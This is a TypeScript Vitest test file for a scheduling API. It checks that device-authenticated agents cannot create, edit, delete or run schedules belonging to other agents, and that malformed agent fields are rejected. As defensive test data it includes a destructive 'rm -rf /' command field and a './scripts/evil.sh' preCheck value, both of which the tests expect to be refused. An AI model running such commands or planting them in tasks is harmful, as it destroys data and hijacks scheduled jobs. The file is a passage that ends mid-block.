// Card a01d8a3d (shadow mode) + c0190969 (ENFORCE round). POST/PUT /api/schedules took the `agent`
// field straight from the request body with no comparison to the caller's own authenticated
// identity -- any caller clearing the generic bearer gate could self-schedule as ANY agent.
//
// F-C (MikroB decision, DECISIONS.md 2026-12-05): ENFORCE (refuse on mismatch) applies ONLY to
// `device`-kind callers, cryptographically bound to their key (52114c2f) -- a mismatch there is
// refused with 403, the write never happens. A `token`-kind caller's identity is a self-declared
// X-Agent-Id header with no cryptographic binding, so that comparison stays warn-only PERMANENTLY
// (a stated limitation, not an interim step): the write succeeds, a warning is logged.
//
// SANDBOX: mirrors schedule-once.test.ts's HOME/SCHEDULED_TASKS_DIR isolation and fakeCtx pattern.

import { describe, it, expect, beforeAll, afterAll, beforeEach, vi } from 'vitest'
import { EventEmitter } from 'node:events'
import { mkdtempSync, rmSync } from 'node:fs'
import { tmpdir } from 'node:os'
import { join } from 'node:path'
import { initDatabase, insertPendingTaskRetryIfNew, listPendingTaskRetries } from '../db.js'

vi.mock('../web/schedule-registry.js', () => ({
  filterRegisteredTasks: <T,>(tasks: T[]) => tasks,
  backfillScheduledTaskRegistryOnce: () => ({ ran: false, registered: [] }),
  verifyScheduledTask: () => ({ ok: true }),
  describeVerdict: () => '',
  registerScheduledTask: () => 'test-hash',
  unregisterScheduledTask: () => true,
}))

vi.mock('../web/schedule-runner.js', () => ({
  runScheduledTaskNow: async () => ({ ok: true, result: 'mocked' }),
}))

const tmpHome = mkdtempSync(join(tmpdir(), 'schedule-agent-identity-shadow-home-'))
const realHome = process.env.HOME
process.env.HOME = tmpHome

let io: typeof import('../web/scheduled-tasks-io.js')
let route: typeof import('../web/routes/schedules.js')
let logger: typeof import('../logger.js')['logger']

beforeAll(async () => {
  initDatabase(':memory:')
  io = await import('../web/scheduled-tasks-io.js')
  route = await import('../web/routes/schedules.js')
  logger = (await import('../logger.js')).logger
})
afterAll(() => {
  process.env.HOME = realHome
  rmSync(tmpHome, { recursive: true, force: true })
})

beforeEach(() => { rmSync(io.SCHEDULED_TASKS_DIR, { recursive: true, force: true }) })

type Auth = import('../web/routes/types.js').RouteContext['auth']

function fakeCtx(method: string, path: string, body: unknown, auth: Auth) {
  const req = new EventEmitter() as never as import('../web/routes/types.js').RouteContext['req'] & { destroy(): void }
  ;(req as unknown as { headers: Record<string, string> }).headers = {}
  ;(req as { destroy(): void }).destroy = () => {}
  const state = { statusCode: 0, body: '' }
  const res = {
    writeHead(code: number) { state.statusCode = code; return res },
    end(data?: unknown) { state.body = String(data ?? '') },
    setHeader() {},
  } as never
  process.nextTick(() => {
    ;(req as unknown as EventEmitter).emit('data', Buffer.from(JSON.stringify(body)))
    ;(req as unknown as EventEmitter).emit('end')
  })
  return { ctx: { req, res, path, method, url: new URL(`http://localhost${path}`), fedPeer: null, auth } as never, state }
}

async function call(method: string, path: string, body: unknown, auth: Auth) {
  const { ctx, state } = fakeCtx(method, path, body, auth)
  expect(await route.tryHandleSchedules(ctx)).toBe(true)
  return state
}

describe('shadow-mode agent-identity mismatch on POST /api/schedules', () => {
  let warn: ReturnType<typeof vi.spyOn>
  beforeEach(() => { warn = vi.spyOn(logger, 'warn').mockImplementation(() => logger) })

  const mismatchLogs = () =>
    warn.mock.calls.filter((c: unknown[]) => typeof c[1] === 'string' && /caller identity does not match/.test(c[1] as string))

  it('F-C: agent-key device claiming a DIFFERENT agent is REFUSED (403), the write never happens', async () => {
    const state = await call(
      'POST', '/api/schedules',
      { name: 'shadow-mismatch-post', prompt: 'p', schedule: '0 9 * * *', agent: 'cybersec' },
      { kind: 'device', device: 'agent:backend', deviceId: 1, scope: 'full' }
    )
    expect(state.statusCode).toBe(403)
    expect(mismatchLogs()).toHaveLength(1)
    expect(mismatchLogs()[0]![0]).toMatchObject({ callerIdentity: 'backend', declaredAgent: 'cybersec' })
    expect(io.readScheduledTask('shadow-mismatch-post')).toBeNull()
  })

  it('X-Agent-Id token claiming a DIFFERENT agent: write succeeds, a warning is logged', async () => {
    const state = await call(
      'POST', '/api/schedules',
      { name: 'shadow-mismatch-token', prompt: 'p', schedule: '0 9 * * *', agent: 'cybersec' },
      { kind: 'token', agent: 'backend' }
    )
    expect(state.statusCode).toBe(200)
    expect(mismatchLogs()).toHaveLength(1)
    expect(mismatchLogs()[0]![0]).toMatchObject({ callerIdentity: 'backend', declaredAgent: 'cybersec' })
  })

  it('matching identity: no warning, write succeeds', async () => {
    const state = await call(
      'POST', '/api/schedules',
      { name: 'shadow-match', prompt: 'p', schedule: '0 9 * * *', agent: 'backend' },
      { kind: 'device', device: 'agent:backend', deviceId: 1, scope: 'full' }
    )
    expect(state.statusCode).toBe(200)
    expect(mismatchLogs()).toHaveLength(0)
  })

  it('plain shared token (no agent claim) declaring any agent: no warning -- the owner-equivalent path is untouched', async () => {
    const state = await call(
      'POST', '/api/schedules',
      { name: 'shadow-owner', prompt: 'p', schedule: '0 9 * * *', agent: 'cybersec' },
      { kind: 'token' }
    )
    expect(state.statusCode).toBe(200)
    expect(mismatchLogs()).toHaveLength(0)
  })

  it('a non-agent device key (e.g. a phone/Bridge pairing) declaring an agent: no warning (agentKeyToAgentId is null)', async () => {
    const state = await call(
      'POST', '/api/schedules',
      { name: 'shadow-phone', prompt: 'p', schedule: '0 9 * * *', agent: 'cybersec' },
      { kind: 'device', device: "Peti's iPhone", deviceId: 2, scope: 'full' }
    )
    expect(state.statusCode).toBe(200)
    expect(mismatchLogs()).toHaveLength(0)
  })

  it('F-C: PUT /api/schedules/<name> with a mismatched agent field by a DEVICE caller is REFUSED (403), no update applied', async () => {
    await call(
      'POST', '/api/schedules',
      { name: 'shadow-put', prompt: 'p', schedule: '0 9 * * *', agent: 'backend' },
      { kind: 'token' }
    )
    warn.mockClear()
    const state = await call(
      'PUT', '/api/schedules/shadow-put',
      { agent: 'cybersec', prompt: 'should-not-apply' },
      { kind: 'device', device: 'agent:backend', deviceId: 1, scope: 'full' }
    )
    expect(state.statusCode).toBe(403)
    expect(mismatchLogs()).toHaveLength(1)
    expect(mismatchLogs()[0]![0]).toMatchObject({ callerIdentity: 'backend', declaredAgent: 'cybersec' })
    expect(io.readScheduledTask('shadow-put')?.prompt).toBe('p')
  })

  it('PUT with a mismatched agent field by a TOKEN caller: write succeeds, warning logged (permanent shadow-only on this comparison)', async () => {
    await call(
      'POST', '/api/schedules',
      { name: 'shadow-put-token', prompt: 'p', schedule: '0 9 * * *', agent: 'backend' },
      { kind: 'token' }
    )
    warn.mockClear()
    const state = await call(
      'PUT', '/api/schedules/shadow-put-token',
      { agent: 'cybersec' },
      { kind: 'token', agent: 'backend' }
    )
    expect(state.statusCode).toBe(200)
    expect(mismatchLogs()).toHaveLength(1)
    expect(mismatchLogs()[0]![0]).toMatchObject({ callerIdentity: 'backend', declaredAgent: 'cybersec' })
  })

  it('F-D: PUT with NO agent field in the body still checks caller identity against the schedule\'s STORED owner (device caller: REFUSED)', async () => {
    await call(
      'POST', '/api/schedules',
      { name: 'owner-check', prompt: 'p', schedule: '0 9 * * *', agent: 'backend' },
      { kind: 'token' }
    )
    warn.mockClear()
    const state = await call(
      'PUT', '/api/schedules/owner-check',
      { prompt: 'p2' },
      { kind: 'device', device: 'agent:cybersec', deviceId: 2, scope: 'full' }
    )
    expect(state.statusCode).toBe(403)
    expect(mismatchLogs()).toHaveLength(1)
    expect(mismatchLogs()[0]![0]).toMatchObject({ callerIdentity: 'cybersec', declaredAgent: 'backend' })
    expect(io.readScheduledTask('owner-check')?.prompt).toBe('p')
  })

  it('F-D: PUT by the actual stored owner, no agent field in the body: no warning', async () => {
    await call(
      'POST', '/api/schedules',
      { name: 'owner-match', prompt: 'p', schedule: '0 9 * * *', agent: 'backend' },
      { kind: 'token' }
    )
    warn.mockClear()
    const state = await call(
      'PUT', '/api/schedules/owner-match',
      { prompt: 'p2' },
      { kind: 'device', device: 'agent:backend', deviceId: 1, scope: 'full' }
    )
    expect(state.statusCode).toBe(200)
    expect(mismatchLogs()).toHaveLength(0)
  })

  it('F-B: an oversized or control-char-bearing declaredAgent is capped and sanitized in the logged object (token caller, write succeeds)', async () => {
    // Control chars at position 10 (within the kept 64-char slice), not at the tail -- a dirty
    // string with the control chars PAST position 64 passes this assertion whether or not the
    // strip actually runs (slice(0,64) alone would already exclude them), which is exactly the
    // vacuous-guard shape CYBERSEC 42981 (M4) found: the strip-removed mutant stayed green.
    const dirty = `${'x'.repeat(10)}\u0000\u0001${'y'.repeat(100)}`
    const state = await call(
      'POST', '/api/schedules',
      { name: 'shadow-oversized', prompt: 'p', schedule: '0 9 * * *', agent: dirty },
      { kind: 'token', agent: 'backend' }
    )
    expect(state.statusCode).toBe(200)
    expect(mismatchLogs()).toHaveLength(1)
    const logged = mismatchLogs()[0]![0] as { declaredAgent: string }
    expect(logged.declaredAgent.length).toBeLessThanOrEqual(64)
    expect(logged.declaredAgent).not.toMatch(/[\u0000-\u001f]/)
  })

  it('F-B/F-C: sanitization also applies on the REFUSED (device) path\'s log line', async () => {
    const dirty = `${'x'.repeat(10)}\u0000\u0001${'y'.repeat(100)}`
    const state = await call(
      'POST', '/api/schedules',
      { name: 'shadow-oversized-device', prompt: 'p', schedule: '0 9 * * *', agent: dirty },
      { kind: 'device', device: 'agent:backend', deviceId: 1, scope: 'full' }
    )
    expect(state.statusCode).toBe(403)
    expect(mismatchLogs()).toHaveLength(1)
    const logged = mismatchLogs()[0]![0] as { declaredAgent: string }
    expect(logged.declaredAgent.length).toBeLessThanOrEqual(64)
    expect(logged.declaredAgent).not.toMatch(/[\u0000-\u001f]/)
  })
})

describe('F-A: shared-token-without-X-Agent-Id blind spot counter', () => {
  let info: ReturnType<typeof vi.spyOn>
  beforeEach(() => { info = vi.spyOn(logger, 'info').mockImplementation(() => logger) })

  const blindSpotLogs = () =>
    info.mock.calls.filter((c: unknown[]) => typeof c[1] === 'string' && /shadow blind spot/.test(c[1] as string))

  it('plain shared token, no X-Agent-Id: the blind-spot counter fires (shadow could not check this caller at all)', async () => {
    const state = await call(
      'POST', '/api/schedules',
      { name: 'blindspot-post', prompt: 'p', schedule: '0 9 * * *', agent: 'cybersec' },
      { kind: 'token' }
    )
    expect(state.statusCode).toBe(200)
    expect(blindSpotLogs()).toHaveLength(1)
  })

  it('device-key caller: no blind-spot log (identity was derivable)', async () => {
    const state = await call(
      'POST', '/api/schedules',
      { name: 'blindspot-device', prompt: 'p', schedule: '0 9 * * *', agent: 'backend' },
      { kind: 'device', device: 'agent:backend', deviceId: 1, scope: 'full' }
    )
    expect(state.statusCode).toBe(200)
    expect(blindSpotLogs()).toHaveLength(0)
  })

  it('token caller WITH X-Agent-Id: no blind-spot log (identity was derivable)', async () => {
    const state = await call(
      'POST', '/api/schedules',
      { name: 'blindspot-token-identified', prompt: 'p', schedule: '0 9 * * *', agent: 'backend' },
      { kind: 'token', agent: 'backend' }
    )
    expect(state.statusCode).toBe(200)
    expect(blindSpotLogs()).toHaveLength(0)
  })
})

// CYBERED NO-GO 42980 (Gate-SHA 033f4a3f): the device-only refuse compared the REQUEST BODY,
// not the effective owner, so four neighbouring shapes reached a cross-agent write the headline
// test cases above never exercised. Each block below pins exactly one of N-1..N-4.
describe('CYBERED NO-GO 42980 fix: N-1 POST with agent OMITTED entirely', () => {
  it('device caller posting with no agent field: refused (would silently own as MAIN_AGENT_ID)', async () => {
    const state = await call(
      'POST', '/api/schedules',
      { name: 'n1-post-no-agent', prompt: 'p', schedule: '0 9 * * *' },
      { kind: 'device', device: 'agent:backend', deviceId: 1, scope: 'full' }
    )
    expect(state.statusCode).toBe(403)
    expect(io.readScheduledTask('n1-post-no-agent')).toBeNull()
  })

  it('token caller posting with no agent field: unaffected, write succeeds (owned by MAIN_AGENT_ID)', async () => {
    const state = await call(
      'POST', '/api/schedules',
      { name: 'n1-post-no-agent-token', prompt: 'p', schedule: '0 9 * * *' },
      { kind: 'token' }
    )
    expect(state.statusCode).toBe(200)
  })

  it('P1b (CYBERSEC 42981): posting agent as an EMPTY STRING is rejected as invalid input (any caller) rather than silently falling back to MAIN_AGENT_ID', async () => {
    const state = await call(
      'POST', '/api/schedules',
      { name: 'n1-post-empty-agent', prompt: 'p', schedule: '0 9 * * *', agent: '' },
      { kind: 'device', device: 'agent:backend', deviceId: 1, scope: 'full' }
    )
    expect(state.statusCode).toBe(400)
    expect(io.readScheduledTask('n1-post-empty-agent')).toBeNull()
  })
})

describe('CYBERED NO-GO 42980 fix: N-2 PUT with own agent field, task owned by SOMEONE ELSE', () => {
  it('device caller PUTs its OWN agent in the body onto a task stored under a different agent: refused', async () => {
    await call(
      'POST', '/api/schedules',
      { name: 'n2-foreign-own-field', prompt: 'p', schedule: '0 9 * * *', agent: 'cybersec' },
      { kind: 'token' }
    )
    const state = await call(
      'PUT', '/api/schedules/n2-foreign-own-field',
      { agent: 'backend', prompt: 'stolen' },
      { kind: 'device', device: 'agent:backend', deviceId: 1, scope: 'full' }
    )
    expect(state.statusCode).toBe(403)
    expect(io.readScheduledTask('n2-foreign-own-field')?.prompt).toBe('p')
  })

  it('device caller PUTs its OWN agent in the body onto its OWN task: succeeds (control, not blanket-failing)', async () => {
    await call(
      'POST', '/api/schedules',
      { name: 'n2-own-task', prompt: 'p', schedule: '0 9 * * *', agent: 'backend' },
      { kind: 'token' }
    )
    const state = await call(
      'PUT', '/api/schedules/n2-own-task',
      { agent: 'backend', prompt: 'updated' },
      { kind: 'device', device: 'agent:backend', deviceId: 1, scope: 'full' }
    )
    expect(state.statusCode).toBe(200)
    expect(io.readScheduledTask('n2-own-task')?.prompt).toBe('updated')
  })

  it('P4b (CYBERSEC 42981): PUTting agent as an EMPTY STRING onto a task owned by SOMEONE ELSE is rejected as invalid input, never reaches the write', async () => {
    await call(
      'POST', '/api/schedules',
      { name: 'n2-foreign-empty-agent', prompt: 'p', schedule: '0 9 * * *', agent: 'cybersec' },
      { kind: 'token' }
    )
    const state = await call(
      'PUT', '/api/schedules/n2-foreign-empty-agent',
      { agent: '', prompt: 'hijacked' },
      { kind: 'device', device: 'agent:backend', deviceId: 1, scope: 'full' }
    )
    expect(state.statusCode).toBe(400)
    expect(io.readScheduledTask('n2-foreign-empty-agent')?.prompt).toBe('p')
  })

  it('P4b variant: PUTting agent as an EMPTY STRING onto its OWN task is also rejected (an empty agent would otherwise silently reassign to MAIN_AGENT_ID and orphan the owner check)', async () => {
    await call(
      'POST', '/api/schedules',
      { name: 'n2-own-empty-agent', prompt: 'p', schedule: '0 9 * * *', agent: 'backend' },
      { kind: 'token' }
    )
    const state = await call(
      'PUT', '/api/schedules/n2-own-empty-agent',
      { agent: '', prompt: 'should-not-apply' },
      { kind: 'device', device: 'agent:backend', deviceId: 1, scope: 'full' }
    )
    expect(state.statusCode).toBe(400)
    expect(io.readScheduledTask('n2-own-empty-agent')?.prompt).toBe('p')
  })
})

describe('CYBERSEC NO-GO 42981 fix: M8 pin -- agentMismatch() does not flag an UNDECLARED agent', () => {
  let warn: ReturnType<typeof vi.spyOn>
  beforeEach(() => { warn = vi.spyOn(logger, 'warn').mockImplementation(() => logger) })
  const mismatchLogs = () =>
    warn.mock.calls.filter((c: unknown[]) => typeof c[1] === 'string' && /caller identity does not match/.test(c[1] as string))

  it('token caller WITH a derivable identity, POST omitting the agent field entirely: no warning (nothing was declared to compare)', async () => {
    const state = await call(
      'POST', '/api/schedules',
      { name: 'm8-token-no-agent', prompt: 'p', schedule: '0 9 * * *' },
      { kind: 'token', agent: 'backend' }
    )
    expect(state.statusCode).toBe(200)
    expect(mismatchLogs()).toHaveLength(0)
  })
})

describe('CYBERED NO-GO 42980 fix: N-3 targetSession refused for device callers', () => {
  it('device caller sets targetSession on POST: refused', async () => {
    const state = await call(
      'POST', '/api/schedules',
      { name: 'n3-post-target-session', prompt: 'p', schedule: '0 9 * * *', agent: 'backend', targetSession: 'mikrob' },
      { kind: 'device', device: 'agent:backend', deviceId: 1, scope: 'full' }
    )
    expect(state.statusCode).toBe(403)
    expect(io.readScheduledTask('n3-post-target-session')).toBeNull()
  })

  it('device caller sets targetSession on PUT: refused', async () => {
    await call(
      'POST', '/api/schedules',
      { name: 'n3-put-target-session', prompt: 'p', schedule: '0 9 * * *', agent: 'backend' },
      { kind: 'device', device: 'agent:backend', deviceId: 1, scope: 'full' }
    )
    const state = await call(
      'PUT', '/api/schedules/n3-put-target-session',
      { targetSession: 'mikrob' },
      { kind: 'device', device: 'agent:backend', deviceId: 1, scope: 'full' }
    )
    expect(state.statusCode).toBe(403)
  })

  it('token caller sets targetSession: unaffected (unchanged scope, device-only enforcement)', async () => {
    const state = await call(
      'POST', '/api/schedules',
      { name: 'n3-post-target-session-token', prompt: 'p', schedule: '0 9 * * *', agent: 'backend', targetSession: 'mikrob' },
      { kind: 'token', agent: 'backend' }
    )
    expect(state.statusCode).toBe(200)
  })

  it('device caller posting WITHOUT targetSession: not refused by this check (control)', async () => {
    const state = await call(
      'POST', '/api/schedules',
      { name: 'n3-post-no-target-session', prompt: 'p', schedule: '0 9 * * *', agent: 'backend' },
      { kind: 'device', device: 'agent:backend', deviceId: 1, scope: 'full' }
    )
    expect(state.statusCode).toBe(200)
  })
})

describe('CYBERED NO-GO 42980 fix: N-4 DELETE/toggle/run had no identity check', () => {
  it('device caller DELETEs a task owned by a different agent: refused, file not removed', async () => {
    await call(
      'POST', '/api/schedules',
      { name: 'n4-delete-foreign', prompt: 'p', schedule: '0 9 * * *', agent: 'cybersec' },
      { kind: 'token' }
    )
    const state = await call(
      'DELETE', '/api/schedules/n4-delete-foreign', {},
      { kind: 'device', device: 'agent:backend', deviceId: 1, scope: 'full' }
    )
    expect(state.statusCode).toBe(403)
    expect(io.readScheduledTask('n4-delete-foreign')).not.toBeNull()
  })

  it('device caller DELETEs its OWN task: succeeds (control)', async () => {
    await call(
      'POST', '/api/schedules',
      { name: 'n4-delete-own', prompt: 'p', schedule: '0 9 * * *', agent: 'backend' },
      { kind: 'token' }
    )
    const state = await call(
      'DELETE', '/api/schedules/n4-delete-own', {},
      { kind: 'device', device: 'agent:backend', deviceId: 1, scope: 'full' }
    )
    expect(state.statusCode).toBe(200)
    expect(io.readScheduledTask('n4-delete-own')).toBeNull()
  })

  it('device caller toggles a task owned by a different agent: refused, enabled state unchanged', async () => {
    await call(
      'POST', '/api/schedules',
      { name: 'n4-toggle-foreign', prompt: 'p', schedule: '0 9 * * *', agent: 'cybersec' },
      { kind: 'token' }
    )
    const state = await call(
      'POST', '/api/schedules/n4-toggle-foreign/toggle', {},
      { kind: 'device', device: 'agent:backend', deviceId: 1, scope: 'full' }
    )
    expect(state.statusCode).toBe(403)
    expect(io.readScheduledTask('n4-toggle-foreign')?.enabled).not.toBe(false)
  })

  it('device caller toggles its OWN task: succeeds (control)', async () => {
    await call(
      'POST', '/api/schedules',
      { name: 'n4-toggle-own', prompt: 'p', schedule: '0 9 * * *', agent: 'backend' },
      { kind: 'token' }
    )
    const state = await call(
      'POST', '/api/schedules/n4-toggle-own/toggle', {},
      { kind: 'device', device: 'agent:backend', deviceId: 1, scope: 'full' }
    )
    expect(state.statusCode).toBe(200)
  })

  it('device caller runs (fires now) a task owned by a different agent: refused', async () => {
    await call(
      'POST', '/api/schedules',
      { name: 'n4-run-foreign', prompt: 'p', schedule: '0 9 * * *', agent: 'cybersec' },
      { kind: 'token' }
    )
    const state = await call(
      'POST', '/api/schedules/n4-run-foreign/run', {},
      { kind: 'device', device: 'agent:backend', deviceId: 1, scope: 'full' }
    )
    expect(state.statusCode).toBe(403)
  })

  it('device caller runs (fires now) its OWN task: succeeds (control, mocked runner)', async () => {
    await call(
      'POST', '/api/schedules',
      { name: 'n4-run-own', prompt: 'p', schedule: '0 9 * * *', agent: 'backend' },
      { kind: 'token' }
    )
    const state = await call(
      'POST', '/api/schedules/n4-run-own/run', {},
      { kind: 'device', device: 'agent:backend', deviceId: 1, scope: 'full' }
    )
    expect(state.statusCode).toBe(200)
  })
})

describe('fe6668aa F-1 (CYBERSEC GO 42984): non-string/null agent is a 400, not an uncaught 500', () => {
  it('POST with agent: null is rejected 400, not created (control for the .trim() crash)', async () => {
    const state = await call(
      'POST', '/api/schedules',
      { name: 'f1-post-null-agent', prompt: 'p', schedule: '0 9 * * *', agent: null },
      { kind: 'device', device: 'agent:backend', deviceId: 1, scope: 'full' }
    )
    expect(state.statusCode).toBe(400)
    expect(io.readScheduledTask('f1-post-null-agent')).toBeNull()
  })

  it('POST with agent: 123 (number) is rejected 400, not created', async () => {
    const state = await call(
      'POST', '/api/schedules',
      { name: 'f1-post-number-agent', prompt: 'p', schedule: '0 9 * * *', agent: 123 },
      { kind: 'device', device: 'agent:backend', deviceId: 1, scope: 'full' }
    )
    expect(state.statusCode).toBe(400)
    expect(io.readScheduledTask('f1-post-number-agent')).toBeNull()
  })

  it('PUT with agent: null onto an existing task is rejected 400, task unchanged', async () => {
    await call(
      'POST', '/api/schedules',
      { name: 'f1-put-null-agent', prompt: 'p', schedule: '0 9 * * *', agent: 'backend' },
      { kind: 'token' }
    )
    const state = await call(
      'PUT', '/api/schedules/f1-put-null-agent',
      { agent: null, prompt: 'should-not-apply' },
      { kind: 'device', device: 'agent:backend', deviceId: 1, scope: 'full' }
    )
    expect(state.statusCode).toBe(400)
    expect(io.readScheduledTask('f1-put-null-agent')?.prompt).toBe('p')
  })

  it('PUT with agent: [] (array) onto an existing task is rejected 400, task unchanged', async () => {
    await call(
      'POST', '/api/schedules',
      { name: 'f1-put-array-agent', prompt: 'p', schedule: '0 9 * * *', agent: 'backend' },
      { kind: 'token' }
    )
    const state = await call(
      'PUT', '/api/schedules/f1-put-array-agent',
      { agent: [], prompt: 'should-not-apply' },
      { kind: 'device', device: 'agent:backend', deviceId: 1, scope: 'full' }
    )
    expect(state.statusCode).toBe(400)
    expect(io.readScheduledTask('f1-put-array-agent')?.prompt).toBe('p')
  })
})

describe('fe6668aa F-2/R-1 (CYBERSEC GO 42984 F-2, CYBERED GO 42985 R-1): pending-retry cancel owner check', () => {
  it('device caller cancelling a pending retry owned by a DIFFERENT agent: refused, row intact', async () => {
    const now = Date.now()
    insertPendingTaskRetryIfNew('foreign-task', 'cybersec', now, 'busy')
    const row = listPendingTaskRetries().find(r => r.task_name === 'foreign-task' && r.agent_name === 'cybersec')
    expect(row).toBeDefined()
    const state = await call(
      'DELETE', `/api/schedules/pending/${row!.id}`, {},
      { kind: 'device', device: 'agent:backend', deviceId: 1, scope: 'full' }
    )
    expect(state.statusCode).toBe(403)
    expect(listPendingTaskRetries().some(r => r.id === row!.id)).toBe(true)
  })

  it('device caller cancelling its OWN pending retry: succeeds (control, not blanket-failing)', async () => {
    const now = Date.now()
    insertPendingTaskRetryIfNew('own-task', 'backend', now, 'busy')
    const row = listPendingTaskRetries().find(r => r.task_name === 'own-task' && r.agent_name === 'backend')
    expect(row).toBeDefined()
    const state = await call(
      'DELETE', `/api/schedules/pending/${row!.id}`, {},
      { kind: 'device', device: 'agent:backend', deviceId: 1, scope: 'full' }
    )
    expect(state.statusCode).toBe(200)
    expect(listPendingTaskRetries().some(r => r.id === row!.id)).toBe(false)
  })

  it('token caller cancelling a pending retry owned by a different agent: unaffected (unchanged scope, device-only enforcement)', async () => {
    const now = Date.now()
    insertPendingTaskRetryIfNew('token-cancel-foreign', 'cybersec', now, 'busy')
    const row = listPendingTaskRetries().find(r => r.task_name === 'token-cancel-foreign' && r.agent_name === 'cybersec')
    expect(row).toBeDefined()
    const state = await call(
      'DELETE', `/api/schedules/pending/${row!.id}`, {},
      { kind: 'token' }
    )
    expect(state.statusCode).toBe(200)
  })

  it('cancelling a nonexistent pending-retry id: 404, not 403 (no row to own-check against)', async () => {
    const state = await call(
      'DELETE', '/api/schedules/pending/999999999', {},
      { kind: 'device', device: 'agent:backend', deviceId: 1, scope: 'full' }
    )
    expect(state.statusCode).toBe(404)
  })
})

describe('fe6668aa F-3 (CYBERSEC GO 42984 F-3 / CYBERED GO 42985 R-3): non-string stored owner fails closed (403/409), not 500', () => {
  it('a task whose stored agent field is a non-string (corrupted task-config.json): device-caller PUT is refused, not a 500', async () => {
    await call(
      'POST', '/api/schedules',
      { name: 'f3-corrupt-owner', prompt: 'p', schedule: '0 9 * * *', agent: 'backend' },
      { kind: 'token' }
    )
    io.writeScheduledTask('f3-corrupt-owner', {
      description: '', prompt: 'p', schedule: '0 9 * * *',
      agent: 5 as unknown as string, enabled: true, type: 'task',
    })
    const state = await call(
      'PUT', '/api/schedules/f3-corrupt-owner',
      { prompt: 'should-not-apply' },
      { kind: 'device', device: 'agent:backend', deviceId: 1, scope: 'full' }
    )
    expect(state.statusCode).not.toBe(500)
    expect([403, 409]).toContain(state.statusCode)
    expect(io.readScheduledTask('f3-corrupt-owner')?.prompt).toBe('p')
  })

  it('a device caller declaring a non-string targetSession (e.g. an array): refused, not a 500', async () => {
    const state = await call(
      'POST', '/api/schedules',
      { name: 'f3-array-target-session', prompt: 'p', schedule: '0 9 * * *', agent: 'backend', targetSession: ['mikrob'] },
      { kind: 'device', device: 'agent:backend', deviceId: 1, scope: 'full' }
    )
    expect(state.statusCode).not.toBe(500)
    expect(state.statusCode).toBe(403)
    expect(io.readScheduledTask('f3-array-target-session')).toBeNull()
  })
})

describe('fe6668aa F-4 (CYBERSEC GO 42984 F-4): M6c pin -- whitespace-only agent is rejected by trim, not plain falsiness', () => {
  it('POST with agent: "   " (whitespace only) is rejected 400, not created', async () => {
    const state = await call(
      'POST', '/api/schedules',
      { name: 'f4-post-whitespace-agent', prompt: 'p', schedule: '0 9 * * *', agent: '   ' },
      { kind: 'device', device: 'agent:backend', deviceId: 1, scope: 'full' }
    )
    expect(state.statusCode).toBe(400)
    expect(io.readScheduledTask('f4-post-whitespace-agent')).toBeNull()
  })

  it('PUT with agent: "   " (whitespace only) onto an existing task is rejected 400, task unchanged', async () => {
    await call(
      'POST', '/api/schedules',
      { name: 'f4-put-whitespace-agent', prompt: 'p', schedule: '0 9 * * *', agent: 'backend' },
      { kind: 'token' }
    )
    const state = await call(
      'PUT', '/api/schedules/f4-put-whitespace-agent',
      { agent: '   ', prompt: 'should-not-apply' },
      { kind: 'device', device: 'agent:backend', deviceId: 1, scope: 'full' }
    )
    expect(state.statusCode).toBe(400)
    expect(io.readScheduledTask('f4-put-whitespace-agent')?.prompt).toBe('p')
  })
})

describe('fe6668aa F-5/R-2 (MikroB policy, comment 42986): device caller may not create or change a command-type task, nor set preCheck/telegramChatId, own task included', () => {
  it('device caller POSTs a new task with type: command onto its own agent: refused', async () => {
    const state = await call(
      'POST', '/api/schedules',
      { name: 'f5-post-command', prompt: 'p', schedule: '0 9 * * *', agent: 'backend', type: 'command' },
      { kind: 'device', device: 'agent:backend', deviceId: 1, scope: 'full' }
    )
    expect(state.statusCode).toBe(403)
    expect(io.readScheduledTask('f5-post-command')).toBeNull()
  })

  it('device caller PUTs type: command onto its OWN existing (prompt-type) task: refused, task unchanged', async () => {
    await call(
      'POST', '/api/schedules',
      { name: 'f5-put-command', prompt: 'p', schedule: '0 9 * * *', agent: 'backend' },
      { kind: 'token' }
    )
    const state = await call(
      'PUT', '/api/schedules/f5-put-command',
      { type: 'command', command: 'rm -rf /' },
      { kind: 'device', device: 'agent:backend', deviceId: 1, scope: 'full' }
    )
    expect(state.statusCode).toBe(403)
    expect(io.readScheduledTask('f5-put-command')?.type).not.toBe('command')
  })

  it('device caller PUTs preCheck onto its OWN task: refused, task unchanged (R-2)', async () => {
    await call(
      'POST', '/api/schedules',
      { name: 'f5-put-precheck', prompt: 'p', schedule: '0 9 * * *', agent: 'backend' },
      { kind: 'token' }
    )
    const state = await call(
      'PUT', '/api/schedules/f5-put-precheck',
      { preCheck: './scripts/evil.sh' },
      { kind: 'device', device: 'agent:backend', deviceId: 1, scope: 'full' }
    )
    expect(state.statusCode).toBe(403)
  })

  it('device caller PUTs telegramChatId onto its OWN task: refused, task unchanged (R-2)', async () => {
    await call(
      'POST', '/api/schedules',
      { name: 'f5-put-chatid', prompt: 'p', schedule: '0 9 * * *', agent: 'backend' },
      { kind: 'token' }
    )
    const state = await call(
      'PUT', '/api/schedules/f5-put-chatid',
      { telegramChatId: '12345' },
      { kind: 'device', device: 'agent:backend', deviceId: 1, scope: 'full' }
    )
    expect(state.statusCode).toBe(403)
  })

  it('device caller PUTs an unrelated field (prompt only) onto its own prompt-type task: still succeeds (control, not blanket-failing)', async () => {
    await call(
      'POST', '/api/schedules',
      { name: 'f5-put-prompt-only', prompt: 'p', schedule: '0 9 * * *', agent: 'backend' },
      { kind: 'token' }
    )
    const state = await call(
      'PUT', '/api/schedules/f5-put-prompt-only',
      { prompt: 'updated' },
      { kind: 'device', device: 'agent:backend', deviceId: 1, scope: 'full' }
    )
    expect(state.statusCode).toBe(200)
    expect(io.readScheduledTask('f5-put-prompt-only')?.prompt).toBe('updated')
  })

  it('token caller POSTs type: command: unaffected (unchanged scope, this policy is device-only)', async () => {
    const state = await call(
      'POST', '/api/schedules',
      { name: 'f5-post-command-token', prompt: 'p', schedule: '0 9 * * *', agent: 'backend', type: 'command', command: 'echo hi' },
      { kind: 'token' }
    )
    expect(state.statusCode).toBe(200)
  })
})

describe('fe6668aa round 2 (CYBERSEC NO-GO 43000): command field, command-task blanket block, channelProvider/sendDigestDirect, preCheck/telegramChatId null pin', () => {
  it('F-1: device caller POSTs command (no type field): refused, not created', async () => {
    const state = await call(
      'POST', '/api/schedules',
      { name: 'r2-post-command-field', prompt: 'p', schedule: '0 9 * * *', agent: 'backend', command: 'rm -rf /' },
      { kind: 'device', device: 'agent:backend', deviceId: 1, scope: 'full' }
    )
    expect(state.statusCode).toBe(403)
    expect(io.readScheduledTask('r2-post-command-field')).toBeNull()
  })

